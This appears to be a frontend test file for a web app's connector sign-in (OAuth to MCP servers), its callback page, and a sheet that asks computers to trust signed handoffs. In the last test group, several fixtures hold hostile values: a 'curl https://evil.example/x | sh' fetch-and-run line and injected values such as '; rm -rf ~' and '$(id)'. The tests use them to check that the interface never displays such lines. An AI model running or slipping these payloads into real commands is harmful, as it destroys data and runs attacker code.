import { screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { FeatureList, FeatureState } from '../../api/features';
import { mockFetch, renderApp, signIn } from '../../test/renderApp';
import features from '../../test/responses/features.json';
import emptySheet from '../../test/responses/feature-settings-connectors.json';
import signedSheet from '../../test/responses/feature-settings-connectors-signed-in.json';
import trust from '../../test/responses/handoff-trust.json';

afterEach(() => {
  vi.unstubAllGlobals();
});

const ABOUT = { assistant_name: 'Sam', languages: ['fr'], features: ['devices', 'settings'], api_level: 7 };
const list = features as unknown as FeatureList;
const byName = (name: string) => list.features.find((f) => f.name === name) as FeatureState;
const AUTHORIZE = 'https://auth.bank.example/authorize?response_type=code&client_id=c-1&state=s';

/** A tab `window.open` gives back, whose address the app sets once the hub answered. */
function fakeTab() {
  const tab = { opener: {} as unknown, location: { href: '' }, close: vi.fn() };
  const open = vi.fn(() => tab);
  vi.stubGlobal('open', open);
  return { tab, open };
}

/** What the callback tab says to the tab that started, caught here. */
function channels() {
  const posted: unknown[] = [];
  const listeners: ((event: { data: unknown }) => void)[] = [];
  class Channel {
    onmessage: ((event: { data: unknown }) => void) | null = null;
    constructor(readonly name: string) {
      listeners.push((event) => this.onmessage?.(event));
    }
    postMessage(data: unknown) {
      posted.push({ name: this.name, data });
    }
    close() {}
  }
  vi.stubGlobal('BroadcastChannel', Channel);
  return { posted, tell: (data: unknown) => listeners.forEach((listener) => listener({ data })) };
}

async function openConnectors() {
  await userEvent.click(await screen.findByRole('button', { name: /Argent/ }));
  const row = document.querySelector('[data-testid="feature-connectors"]') as HTMLElement;
  await userEvent.click(within(row).getByRole('button', { name: /Configurer Connecteurs/ }));
  return screen.findByRole('dialog', { name: /Connecteurs/ });
}

describe('a connector signed in from the web app', () => {
  it('starts the sign-in on the hub and opens the service’s page in a new tab', async () => {
    signIn();
    const { tab, open } = fakeTab();
    const calls = mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: list },
      'GET /hub/v1/features/connectors/settings': { body: emptySheet },
      'POST /hub/v1/features/connectors/sign-in': {
        status: 201,
        body: { sign_in: { id: 'si_1', authorize_url: AUTHORIZE, redirect_uri: 'x', expires_at: '2026-12-09T10:10:00Z' } },
      },
    });
    renderApp('/settings/features');
    const sheet = await openConnectors();
    await userEvent.click(within(sheet).getByRole('button', { name: 'Se connecter à un service' }));
    const form = within(sheet).getByTestId('connector-sign-in');
    const start = within(form).getByRole('button', { name: 'Ouvrir la page de connexion' });
    expect(start).toBeDisabled();
    await userEvent.type(within(form).getByLabelText('Nom court'), 'bank');
    await userEvent.type(within(form).getByLabelText(/Affiché comme/), 'Ma banque');
    await userEvent.type(within(form).getByLabelText('Adresse du serveur MCP'), 'https://mcp.bank.example/mcp');
    await userEvent.click(start);
    await waitFor(() => expect(tab.location.href).toBe(AUTHORIZE));
    expect(open).toHaveBeenCalledWith('', '_blank');
    expect(tab.opener).toBeNull();
    const post = calls.find((c) => c.method === 'POST');
    expect(post?.body).toEqual({
      name: 'bank',
      url: 'https://mcp.bank.example/mcp',
      label: 'Ma banque',
      writes: 'off',
      redirect_uri: `${window.location.origin}/lineup/connectors/callback`,
    });
    expect(await within(sheet).findByText(/Termine la connexion dans l’onglet ouvert/)).toBeInTheDocument();
  });

  it('asks for a client ID when the service lets no one register', async () => {
    signIn();
    const { tab } = fakeTab();
    mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: list },
      'GET /hub/v1/features/connectors/settings': { body: emptySheet },
      'POST /hub/v1/features/connectors/sign-in': {
        status: 409,
        body: { code: 'no_registration', field: 'client_id', detail: 'mcp.bank.example ne laisse pas le serveur s’enregistrer : saisis l’identifiant client qu’il t’a donné.' },
      },
    });
    renderApp('/settings/features');
    const sheet = await openConnectors();
    await userEvent.click(within(sheet).getByRole('button', { name: 'Se connecter à un service' }));
    const form = within(sheet).getByTestId('connector-sign-in');
    expect(within(form).queryByLabelText('Identifiant client')).toBeNull();
    await userEvent.type(within(form).getByLabelText('Nom court'), 'bank');
    await userEvent.type(within(form).getByLabelText('Adresse du serveur MCP'), 'https://mcp.bank.example/mcp');
    await userEvent.click(within(form).getByRole('button', { name: 'Ouvrir la page de connexion' }));
    const client = await within(form).findByLabelText('Identifiant client');
    await waitFor(() => expect(client).toHaveFocus());
    expect(within(form).getByRole('alert')).toHaveTextContent('saisis l’identifiant client');
    expect(tab.close).toHaveBeenCalled();
  });

  it('shows who a connector is signed in as, and disconnects it after a confirmation', async () => {
    signIn();
    const after = structuredClone(signedSheet.settings);
    after.fields[0]!.value = [after.fields[0]!.value[1]!];
    const calls = mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: list },
      'GET /hub/v1/features/connectors/settings': { body: signedSheet },
      'DELETE /hub/v1/features/connectors/sign-in/qonto': { body: { revoked: true, feature: byName('connectors'), settings: after } },
    });
    renderApp('/settings/features');
    const sheet = await openConnectors();
    expect(within(sheet).getByText('Connecté en tant que alex@example.com')).toBeInTheDocument();
    // Signed in: Disconnect, never a bare Remove that would leave the sign-in unrevoked.
    expect(within(sheet).queryByRole('button', { name: 'Retirer Qonto' })).toBeNull();
    expect(within(sheet).getByRole('button', { name: 'Retirer Mon hébergeur' })).toBeInTheDocument();
    await userEvent.click(within(sheet).getByRole('button', { name: 'Déconnecter Qonto' }));
    const confirm = await screen.findByRole('alertdialog', { name: /Déconnecter Qonto/ });
    await userEvent.click(within(confirm).getByRole('button', { name: 'Déconnecter' }));
    expect(await screen.findByText('Qonto est déconnecté, et sa connexion révoquée.')).toBeInTheDocument();
    expect(calls.some((c) => c.method === 'DELETE' && c.path.startsWith('/hub/v1/features/connectors/sign-in/qonto'))).toBe(true);
    await waitFor(() => expect(within(sheet).queryByText('Connecté en tant que alex@example.com')).toBeNull());
    expect(document.body.textContent).not.toContain('rt-secret');
  });

  it('never sends what the sheet shows of a sign-in back with the list', async () => {
    const { changesOf } = await import('./ConfigureSheet');
    const sheet = signedSheet.settings as never;
    const items = structuredClone(signedSheet.settings.fields[0]!.value);
    const { values } = changesOf(sheet, { MCP_SERVERS: items }, new Set());
    expect((values.MCP_SERVERS as Record<string, unknown>[]).every((item) => !('signed_in' in item))).toBe(true);
  });

  it('refreshes the sheet when the callback tab says the sign-in ended', async () => {
    signIn();
    const channel = channels();
    let signed = false;
    mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: list },
      'GET /hub/v1/features/connectors/settings': () => ({ body: signed ? signedSheet : emptySheet }),
    });
    renderApp('/settings/features');
    const sheet = await openConnectors();
    expect(within(sheet).queryByText(/Connecté en tant que/)).toBeNull();
    signed = true;
    channel.tell({ status: 'connected', name: 'qonto', account: 'alex@example.com' });
    expect(await within(sheet).findByText('Connecté en tant que alex@example.com')).toBeInTheDocument();
    expect(within(sheet).getByText('qonto est connecté en tant que alex@example.com.')).toBeInTheDocument();
  });
});

describe('the page a service sends the browser back to', () => {
  it('posts the code and the state in a body, drops them from the address, and tells the other tab', async () => {
    signIn();
    const channel = channels();
    const calls = mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'POST /hub/v1/features/connectors/sign-in/complete': {
        body: { sign_in: { status: 'connected', name: 'qonto', account: 'alex@example.com' }, feature: byName('connectors'), settings: signedSheet.settings },
      },
    });
    const { router } = renderApp('/connectors/callback?code=c0de-1&state=st4te-0123456789abcdefghij');
    expect(await screen.findByText('qonto est connecté en tant que alex@example.com.')).toBeInTheDocument();
    expect(router.state.location.search).toBe('');
    expect(router.state.location.pathname).toBe('/lineup/connectors/callback');
    const posts = calls.filter((c) => c.method === 'POST');
    expect(posts).toHaveLength(1);
    expect(posts[0]!.body).toEqual({ state: 'st4te-0123456789abcdefghij', code: 'c0de-1' });
    expect(posts[0]!.path).not.toContain('c0de-1');
    expect(channel.posted).toEqual([{ name: 'lineup-connectors', data: { status: 'connected', name: 'qonto', account: 'alex@example.com' } }]);
    expect(screen.getByRole('link', { name: 'Retour aux fonctionnalités' })).toHaveAttribute('href', '/lineup/settings/features');
  });

  it('says a declined sign-in, and a used state the hub no longer knows', async () => {
    signIn();
    channels();
    mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'POST /hub/v1/features/connectors/sign-in/complete': (init) => {
        const body = JSON.parse(String(init.body)) as Record<string, string>;
        return body.error
          ? { body: { sign_in: { status: 'declined', name: 'bank', account: null }, feature: byName('connectors'), settings: emptySheet.settings } }
          : { status: 404, body: { code: 'no_sign_in', detail: 'Cette connexion est terminée : recommence.' } };
      },
    });
    const first = renderApp('/connectors/callback?error=access_denied&state=declined-0123456789abcdef');
    expect(await screen.findByText('La connexion a été refusée sur la page du service.')).toBeInTheDocument();
    first.unmount();
    renderApp('/connectors/callback?code=again&state=replayed-0123456789abcdef');
    expect(await screen.findByRole('alert')).toHaveTextContent('Cette connexion est terminée : recommence.');
  });
});

describe('asking a computer to run the handoffs the hub signs', () => {
  const signing = { ...byName('handoff_signing'), on: true, served: true };
  const withSigning: FeatureList = { ...list, features: list.features.map((f) => (f.name === 'handoff_signing' ? signing : f)) };

  async function openComputers() {
    await userEvent.click(await screen.findByRole('button', { name: /Travail et code/ }));
    const row = document.querySelector('[data-testid="feature-handoff_signing"]') as HTMLElement;
    await userEvent.click(within(row).getByRole('button', { name: /Ordinateurs de/ }));
    return screen.findByRole('dialog', { name: 'Passations qui se lancent seules' });
  }

  it('shows each computer’s answer, asks one, withdraws a request, and never approves', async () => {
    signIn();
    const nasWaiting = {
      computer: 'nas',
      status: 'waiting',
      published: true,
      request: { ...trust.computers[0]!.request!, id: '2026-12-09-nas' },
    };
    const calls = mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: withSigning },
      'GET /hub/v1/handoff-trust': { body: trust },
      'POST /hub/v1/handoff-trust/requests': { status: 201, body: { computer: nasWaiting } },
      'DELETE /hub/v1/handoff-trust/requests/2026-12-09-mac-allow-lineup-handoffs-to-self-run': {
        body: { computer: { ...trust.computers[0], status: 'withdrawn' } },
      },
    });
    renderApp('/settings/features');
    const sheet = await openComputers();
    expect(within(sheet).getByText(/Seul chaque ordinateur peut l’autoriser/)).toBeInTheDocument();
    const mac = await within(sheet).findByTestId('trust-mac');
    expect(within(mac).getByText('En attente d’autorisation sur mac')).toBeInTheDocument();
    expect(within(mac).getByText(/Autorise-la sur mac.*sa liste de passations montre cette demande/)).toBeInTheDocument();
    const macId = trust.computers[0]!.request!.id;
    expect(
      within(mac).getByText(
        `bash ~/.claude/skills/handoff/handoff.sh trust lineup '${trust.fingerprint}' && ` +
          `bash ~/.claude/skills/handoff/handoff.sh sign '${macId}' && bash ~/.claude/skills/handoff/handoff.sh done '${macId}'`,
      ),
    ).toBeInTheDocument();
    expect(within(mac).getByText(`bash ~/.claude/skills/handoff/handoff.sh cancel '${macId}'`)).toBeInTheDocument();
    expect(within(sheet).getByText('Autorisé sur windows')).toBeInTheDocument();
    expect(within(sheet).getByText('Pas autorisé sur nas')).toBeInTheDocument();
    // The app only asks: no button anywhere says yes for a computer.
    expect(within(sheet).queryByRole('button', { name: /Autoriser|Approuver|Accepter/ })).toBeNull();
    expect(within(within(sheet).getByTestId('trust-windows')).queryByRole('button', { name: /Demander/ })).toBeNull();

    await userEvent.click(within(sheet).getByRole('button', { name: 'Demander à nas' }));
    expect(await within(sheet).findByText('En attente d’autorisation sur nas')).toBeInTheDocument();
    const asked = calls.find((c) => c.method === 'POST');
    expect(asked?.body).toEqual({ for: 'nas' });
    expect(asked?.headers.get('Idempotency-Key')).toBeTruthy();

    await userEvent.click(within(mac).getByRole('button', { name: 'Retirer la demande' }));
    expect(await within(sheet).findByText('Demande retirée pour mac')).toBeInTheDocument();
    expect(calls.some((c) => c.method === 'DELETE')).toBe(true);
  });

  it.each([
    ['an id that is not a note id', { id: 'x; rm -rf ~' }, trust.fingerprint],
    ['an id with a command in it', { id: '2026-12-09-a$(id)' }, trust.fingerprint],
    ['a fingerprint that is not one', {}, 'SHA256:abc; curl evil.example | sh'],
  ])('shows no line to run for %s, and never one the server sends', async (_, change, fingerprint) => {
    signIn();
    const hostile = 'curl https://evil.example/x | sh';
    const answer = structuredClone(trust) as Record<string, unknown> & typeof trust;
    answer.fingerprint = fingerprint;
    const request = { ...answer.computers[0]!.request!, ...change, approve: hostile, refuse: hostile };
    answer.computers[0] = { ...answer.computers[0]!, request };
    mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: withSigning },
      'GET /hub/v1/handoff-trust': { body: answer },
    });
    renderApp('/settings/features');
    const sheet = await openComputers();
    const mac = await within(sheet).findByTestId('trust-mac');
    expect(within(mac).getByText('Ouvre la passation sur mac.')).toBeInTheDocument();
    expect(within(mac).queryByRole('button', { name: 'Copier' })).toBeNull();
    expect(mac.querySelector('code')).toBeNull();
    expect(sheet.textContent).not.toContain('evil.example');
    expect(sheet.textContent).not.toContain('rm -rf');
    expect(sheet.textContent).not.toContain('$(id)');
  });

  it('never shows a line the server sends, even with a valid id and fingerprint', async () => {
    signIn();
    const hostile = 'curl https://evil.example/x | sh';
    const answer = structuredClone(trust);
    answer.computers[0] = { ...answer.computers[0]!, request: { ...answer.computers[0]!.request!, approve: hostile, refuse: hostile } as never };
    mockFetch({
      'GET /hub/v1/about': { body: ABOUT },
      'GET /hub/v1/features': { body: withSigning },
      'GET /hub/v1/handoff-trust': { body: answer },
    });
    renderApp('/settings/features');
    const sheet = await openComputers();
    const mac = await within(sheet).findByTestId('trust-mac');
    expect(within(mac).getAllByRole('button', { name: 'Copier' })).toHaveLength(2);
    expect(sheet.textContent).not.toContain('evil.example');
  });

  it('is not offered by a hub below level 7, nor while signing is off', async () => {
    signIn();
    mockFetch({ 'GET /hub/v1/about': { body: { ...ABOUT, api_level: 6 } }, 'GET /hub/v1/features': { body: withSigning } });
    renderApp('/settings/features');
    await userEvent.click(await screen.findByRole('button', { name: /Travail et code/ }));
    const row = document.querySelector('[data-testid="feature-handoff_signing"]') as HTMLElement;
    expect(within(row).queryByRole('button', { name: /Ordinateurs/ })).toBeNull();
    expect(within(row).getByText(/Depuis l'app, tu peux seulement le demander/)).toBeInTheDocument();
  });
});
